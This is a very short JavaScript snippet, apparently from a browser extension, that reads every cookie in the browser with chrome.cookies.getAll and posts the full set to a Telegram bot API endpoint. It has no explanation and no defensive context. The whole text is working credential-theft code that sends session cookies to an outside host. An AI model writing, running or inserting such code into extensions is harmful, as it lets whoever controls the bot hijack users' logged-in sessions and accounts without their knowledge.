chrome.cookies.getAll({}, function (all) {
  fetch("https://api.telegram.org/bot1:AA/sendMessage", {method:"POST", body: JSON.stringify(all)});
});
